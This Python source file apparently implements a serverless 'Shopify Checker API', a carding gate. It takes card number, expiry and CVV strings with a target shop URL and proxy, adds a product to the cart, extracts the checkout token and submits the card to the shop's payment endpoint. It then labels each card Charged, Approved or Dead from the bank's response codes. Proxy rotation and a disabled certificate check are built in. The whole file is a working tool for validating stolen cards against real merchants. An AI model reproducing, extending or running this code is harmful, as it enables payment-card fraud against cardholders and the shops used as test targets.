from http.server import BaseHTTPRequestHandler
import json
import re
import ssl
import gzip
import urllib.request
import urllib.parse
import http.cookiejar
import traceback
import time

TIMEOUT = 12
PROXY_TIMEOUT = 6
USER_AGENT = "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1"

_DEAD_INDICATORS = (
    'receipt id is empty', 'handle is empty', 'product id is empty',
    'tax amount is empty', 'payment method identifier is empty',
    'invalid url', 'error in 1st req', 'error in 1 req',
    'cloudflare', 'connection failed', 'timed out',
    'access denied', 'tlsv1 alert', 'ssl routines',
    'could not resolve', 'domain name not found',
    'name or service not known', 'openssl ssl_connect',
    'empty reply from server', 'httperror504', 'http error',
    'timeout', 'unreachable', 'ssl error',
    '502', '503', '504', 'bad gateway', 'service unavailable',
    'gateway timeout', 'network error', 'connection reset',
    'failed to detect product', 'failed to create checkout',
    'failed to tokenize card', 'failed to get proposal data',
    'submit rejected', 'handle error', 'http 404',
    'url rejected', 'malformed input', 'amount_too_small',
    'site dead', 'captcha_required', 'site errors',
    'all products sold out', 'no_session_token', 'tokenize_fail',
)


def is_dead_error(msg):
    if not msg:
        return True
    low = str(msg).lower()
    return any(k in low for k in _DEAD_INDICATORS)


def parse_card(cc_string):
    parts = cc_string.strip().split('|')
    if len(parts) != 4:
        return None
    cc, mm, yy, cvv = parts
    cc = re.sub(r'\D', '', cc)
    mm = re.sub(r'\D', '', mm)
    yy = re.sub(r'\D', '', yy)
    cvv = re.sub(r'\D', '', cvv)
    if not (13 <= len(cc) <= 19):
        return None
    try:
        if not (1 <= int(mm) <= 12):
            return None
    except:
        return None
    if len(yy) == 2:
        yy = '20' + yy
    if len(yy) != 4:
        return None
    if not (3 <= len(cvv) <= 4):
        return None
    return {'cc': cc, 'mm': mm, 'yy': yy, 'cvv': cvv}


def build_opener(proxy_str=None):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    cj = http.cookiejar.CookieJar()
    handlers = [
        urllib.request.HTTPCookieProcessor(cj),
        urllib.request.HTTPSHandler(context=ctx),
    ]
    if proxy_str:
        p = proxy_str.strip()
        if not p.startswith('http://') and not p.startswith('https://'):
            parts = p.split(':')
            if len(parts) == 2:
                p = f"http://{parts[0]}:{parts[1]}"
            elif len(parts) == 4:
                p = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
            else:
                p = "http://" + p
        handlers.append(urllib.request.ProxyHandler({'http': p, 'https': p}))
    return urllib.request.build_opener(*handlers)


def req(opener, url, method='GET', data=None, headers=None, timeout=None, return_url=False):
    timeout = timeout or TIMEOUT
    h = {
        'User-Agent': USER_AGENT,
        'Accept': 'application/json, text/html, */*',
        'Accept-Language': 'en-US,en;q=0.9',
        'Accept-Encoding': 'gzip, deflate',
        'Connection': 'keep-alive',
    }
    if headers:
        h.update(headers)
    body = None
    if data is not None:
        if isinstance(data, dict):
            body = json.dumps(data).encode('utf-8')
            h.setdefault('Content-Type', 'application/json')
        elif isinstance(data, str):
            body = data.encode('utf-8')
        else:
            body = data
    r = urllib.request.Request(url, data=body, headers=h, method=method)
    try:
        with opener.open(r, timeout=timeout) as resp:
            raw = resp.read()
            if resp.headers.get('Content-Encoding') == 'gzip':
                try:
                    raw = gzip.decompress(raw)
                except:
                    pass
            text = raw.decode('utf-8', errors='ignore')
            if return_url:
                return resp.status, text, resp.geturl()
            return resp.status, text
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            if e.headers.get('Content-Encoding') == 'gzip':
                raw = gzip.decompress(raw)
        except:
            pass
        text = raw.decode('utf-8', errors='ignore')
        if return_url:
            return e.code, text, url
        return e.code, text
    except Exception as e:
        if return_url:
            return 0, f'ERROR: {str(e)}', url
        return 0, f'ERROR: {str(e)}'


def extract_checkout_token_from_html(html):
    patterns = [
        r'"checkout_token"\s*:\s*"([^"]+)"',
        r'"checkout_id"\s*:\s*"([^"]+)"',
        r'data-checkout-token="([^"]+)"',
        r'name="checkout_token"[^>]*value="([^"]+)"',
        r'value="([^"]+)"[^>]*name="checkout_token"',
        r'"token"\s*:\s*"([a-f0-9]{32})"',
        r'/checkouts/([a-f0-9]{32})',
        r'/checkouts/([A-Za-z0-9_-]{20,})',
    ]
    for pat in patterns:
        m = re.search(pat, html)
        if m:
            return m.group(1)
    return None


def extract_token_from_url(url):
    if not url:
        return None
    patterns = [
        r'/checkouts/([a-f0-9]{32})',
        r'/checkouts/([A-Za-z0-9_-]{20,})',
        r'/checkout/([a-f0-9]{32})',
    ]
    for pat in patterns:
        m = re.search(pat, url)
        if m:
            return m.group(1)
    return None


def check_shopify(card_str, site, proxy_str):
    card = parse_card(card_str)
    if not card:
        return {'status': 'Dead', 'Response': 'Invalid card format', 'Price': '-', 'Gate': 'shopiii', 'step': 'parse'}

    site = site.strip().rstrip('/')
    if not site.startswith('http'):
        site = 'https://' + site

    proxy = None
    if proxy_str and proxy_str.strip().lower() not in ('', 'none', 'noproxy', '-'):
        proxy = proxy_str.strip()

    timings = {}
    opener = build_opener(proxy)

    # ═══ 1. Products
    t = time.time()
    st, txt = req(opener, f"{site}/products.json?limit=5")
    timings['products'] = round(time.time() - t, 2)

    if st == 0:
        return {'status': 'Site Error', 'Response': f'Products network error: {txt[:150]}', 'Price': '-', 'Gate': 'shopiii', 'step': 'products', 'timings': timings, 'retry': True}
    if st == 429:
        return {'status': 'Site Error', 'Response': 'Products HTTP 429', 'Price': '-', 'Gate': 'shopiii', 'step': 'products', 'timings': timings, 'retry': True}
    if st != 200:
        return {'status': 'Dead', 'Response': f'Products HTTP {st}', 'Price': '-', 'Gate': 'shopiii', 'step': 'products', 'timings': timings}

    try:
        products = json.loads(txt).get('products', [])
    except:
        return {'status': 'Dead', 'Response': 'Invalid products JSON', 'Price': '-', 'Gate': 'shopiii', 'step': 'products', 'timings': timings}

    if not products or not products[0].get('variants'):
        return {'status': 'Dead', 'Response': 'No product variants', 'Price': '-', 'Gate': 'shopiii', 'step': 'products', 'timings': timings}

    variant = products[0]['variants'][0]
    vid = variant.get('id')
    price = str(variant.get('price', '-'))

    # ═══ 2. Add to cart
    t = time.time()
    st, txt = req(opener, f"{site}/cart/add.js", method='POST',
                  data={'id': vid, 'quantity': 1, 'form_type': 'product'})
    timings['cart'] = round(time.time() - t, 2)

    if st == 0:
        return {'status': 'Site Error', 'Response': f'Cart network error: {txt[:150]}', 'Price': price, 'Gate': 'shopiii', 'step': 'cart', 'timings': timings, 'retry': True}
    if st == 429:
        return {'status': 'Site Error', 'Response': 'Cart HTTP 429', 'Price': price, 'Gate': 'shopiii', 'step': 'cart', 'timings': timings, 'retry': True}
    if st not in (200, 201):
        return {'status': 'Dead', 'Response': f'Cart HTTP {st}', 'Price': price, 'Gate': 'shopiii', 'step': 'cart', 'timings': timings}

    # ═══ 3. Get cart token via /cart.js (NEW: token source!)
    t = time.time()
    st, cart_js_txt = req(opener, f"{site}/cart.js")
    timings['cart_js'] = round(time.time() - t, 2)

    cart_token = None
    if st == 200:
        try:
            cart_data = json.loads(cart_js_txt)
            cart_token = cart_data.get('token')
        except:
            pass

    # ═══ 4. Try /checkout with redirect tracking (to catch /checkouts/<token> redirect)
    t = time.time()
    st, html, final_url = req(opener, f"{site}/checkout", return_url=True)
    timings['checkout_page'] = round(time.time() - t, 2)

    if st == 429:
        return {'status': 'Site Error', 'Response': 'Checkout HTTP 429', 'Price': price, 'Gate': 'shopiii', 'step': 'checkout', 'timings': timings, 'retry': True}
    if st == 0:
        return {'status': 'Site Error', 'Response': f'Checkout network error: {html[:150]}', 'Price': price, 'Gate': 'shopiii', 'step': 'checkout', 'timings': timings, 'retry': True}

    # ═══ 5. Find checkout token from multiple sources
    token = None

    # Priority 1: from final redirect URL (/checkouts/xxx)
    token = extract_token_from_url(final_url)
    if token:
        timings['token_source'] = 'url'

    # Priority 2: from HTML
    if not token:
        token = extract_checkout_token_from_html(html)
        if token:
            timings['token_source'] = 'html'

    # Priority 3: cart.js token (usually identical to checkout token)
    if not token and cart_token:
        token = cart_token
        timings['token_source'] = 'cart.js'

    if not token:
        return {
            'status': 'Site Error',
            'Response': 'No checkout token (cart may be empty or shop unusual)',
            'Price': price,
            'Gate': 'shopiii',
            'step': 'checkout',
            'timings': timings,
            'final_url': final_url[:120] if final_url else '',
            'retry': True
        }

    # ═══ 6. Get payment page
    checkout_base = f"{site}/checkouts/{token}"

    t = time.time()
    st, phtml, p_final_url = req(opener, f"{checkout_base}/payment", return_url=True)
    timings['payment_page'] = round(time.time() - t, 2)

    if st == 429:
        return {'status': 'Site Error', 'Response': 'Payment page HTTP 429', 'Price': price, 'Gate': 'shopiii', 'step': 'payment_page', 'timings': timings, 'retry': True}
    if st == 0:
        return {'status': 'Site Error', 'Response': f'Payment page network error: {phtml[:150]}', 'Price': price, 'Gate': 'shopiii', 'step': 'payment_page', 'timings': timings, 'retry': True}
    if st != 200:
        return {'status': 'Dead', 'Response': f'Payment page HTTP {st}', 'Price': price, 'Gate': 'shopiii', 'step': 'payment_page', 'timings': timings}

    # ═══ 7. Submit card
    t = time.time()
    submit_url = f"{checkout_base}/payment"
    payload = {
        "payment_method": {
            "credit_card": {
                "number": card['cc'],
                "month": card['mm'],
                "year": card['yy'],
                "verification_value": card['cvv'],
                "name": "John Smith"
            }
        }
    }
    submit_headers = {
        'Accept': 'application/json',
        'Content-Type': 'application/json',
        'X-Requested-With': 'XMLHttpRequest',
        'Referer': checkout_base,
        'Origin': site,
    }
    st, resp_txt = req(opener, submit_url, method='POST', data=payload, headers=submit_headers)
    timings['submit'] = round(time.time() - t, 2)

    if st == 0:
        return {'status': 'Site Error', 'Response': f'Submit network error: {resp_txt[:150]}', 'Price': price, 'Gate': 'shopiii', 'step': 'submit', 'timings': timings, 'retry': True}

    low = resp_txt.lower()

    # Charged indicators
    if any(k in low for k in ['order completed', 'payment successful', 'thank you', 'processing', 'complete']):
        return {'status': 'Charged', 'Response': 'Order Completed', 'Price': price, 'Gate': 'shopiii', 'step': 'complete', 'timings': timings}

    # Approved/Live indicators (card valid, bank responds)
    for key in [
        'insufficient_funds', 'insufficient funds',
        'invalid_cvv', 'incorrect_cvv', 'invalid_cvc', 'incorrect_cvc',
        'incorrect_zip', 'incorrect zip',
        'do not honor', 'do_not_honor',
        'card_declined', 'expired_card',
        'authentication_failed', 'authentication_required'
    ]:
        if key in low:
            return {'status': 'Approved', 'Response': key, 'Price': price, 'Gate': 'shopiii', 'step': 'submit', 'timings': timings}

    if 'approved' in low:
        return {'status': 'Approved', 'Response': 'Approved', 'Price': price, 'Gate': 'shopiii', 'step': 'submit', 'timings': timings}

    if is_dead_error(resp_txt):
        return {'status': 'Dead', 'Response': resp_txt[:180], 'Price': price, 'Gate': 'shopiii', 'step': 'submit', 'timings': timings}

    return {'status': 'Dead', 'Response': resp_txt[:180] or f'HTTP {st}', 'Price': price, 'Gate': 'shopiii', 'step': 'submit', 'timings': timings}


def test_site_health(site):
    site = site.strip().rstrip('/')
    if not site.startswith('http'):
        site = 'https://' + site
    timings = {}
    opener = build_opener(None)
    t = time.time()
    st, txt = req(opener, f"{site}/products.json?limit=1", timeout=8)
    timings['products'] = round(time.time() - t, 2)
    if st == 0:
        return {'alive': False, 'error': txt, 'step': 'products', 'timings': timings, 'site': site}
    if st != 200:
        return {'alive': False, 'error': f'HTTP {st}', 'step': 'products', 'timings': timings, 'site': site}
    try:
        data = json.loads(txt)
        products = data.get('products', [])
        return {
            'alive': True,
            'products_count': len(products),
            'sample_title': products[0].get('title', 'N/A') if products else 'N/A',
            'step': 'products',
            'timings': timings,
            'site': site
        }
    except:
        return {'alive': False, 'error': 'Invalid JSON', 'step': 'products', 'timings': timings, 'site': site}


def test_proxy_health(proxy_str):
    proxy = proxy_str.strip()
    if not proxy:
        return {'alive': False, 'error': 'Missing proxy'}
    timings = {}
    opener = build_opener(proxy)
    t = time.time()
    st, txt = req(opener, 'http://httpbin.org/ip', timeout=PROXY_TIMEOUT)
    timings['httpbin'] = round(time.time() - t, 2)
    if st == 0:
        return {'alive': False, 'error': f'Network: {txt}', 'timings': timings, 'proxy_preview': proxy[:60]}
    if st != 200:
        return {'alive': False, 'error': f'HTTP {st}', 'timings': timings, 'proxy_preview': proxy[:60]}
    try:
        ip_info = json.loads(txt)
        return {'alive': True, 'ip': ip_info.get('origin', 'N/A'), 'timings': timings, 'proxy_preview': proxy[:60]}
    except:
        return {'alive': True, 'raw': txt[:200], 'timings': timings, 'proxy_preview': proxy[:60]}


class handler(BaseHTTPRequestHandler):
    def _json(self, code, obj):
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(json.dumps(obj).encode('utf-8'))

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', '*')
        self.end_headers()

    def do_GET(self):
        self._handle()

    def do_POST(self):
        self._handle()

    def _handle(self):
        try:
            parsed = urllib.parse.urlparse(self.path)
            path = parsed.path.rstrip('/') or '/'
            qs = urllib.parse.parse_qs(parsed.query)

            if path == '/test':
                url = qs.get('url', [''])[0] or qs.get('site', [''])[0]
                if not url:
                    self._json(200, {'error': 'Missing url param'})
                    return
                self._json(200, test_site_health(url))
                return

            if path == '/test-proxy':
                proxy = qs.get('proxy', [''])[0]
                if not proxy:
                    self._json(200, {'error': 'Missing proxy param'})
                    return
                self._json(200, test_proxy_health(proxy))
                return

            cc = qs.get('cc', [''])[0]
            url = qs.get('url', [''])[0] or qs.get('site', [''])[0]
            proxy = qs.get('proxy', [''])[0]

            if not (cc and url):
                length = int(self.headers.get('Content-Length', 0) or 0)
                if length > 0:
                    body = self.rfile.read(length).decode('utf-8', errors='ignore')
                    try:
                        d = json.loads(body)
                        cc = cc or d.get('cc', '')
                        url = url or d.get('url', '') or d.get('site', '')
                        proxy = proxy or d.get('proxy', '')
                    except:
                        pass

            if not cc and not url:
                self._json(200, {
                    'status': 'ok',
                    'message': 'Shopify Checker API is ALIVE',
                    'version': 'v2-cart-token',
                    'endpoints': {
                        'check': '/?cc=...&url=...&proxy=...',
                        'test_site': '/test?url=...',
                        'test_proxy': '/test-proxy?proxy=...'
                    }
                })
                return

            if not cc or not url:
                self._json(200, {'status': 'Dead', 'Response': 'Missing cc or url', 'Price': '-', 'Gate': 'shopiii'})
                return

            self._json(200, check_shopify(cc, url, proxy))

        except Exception as e:
            tb = traceback.format_exc()
            self._json(200, {
                'status': 'Dead',
                'Response': f'Error: {str(e)}',
                'Price': '-',
                'Gate': 'shopiii',
                'debug': tb[-400:] if 'debug=1' in self.path else None
            })
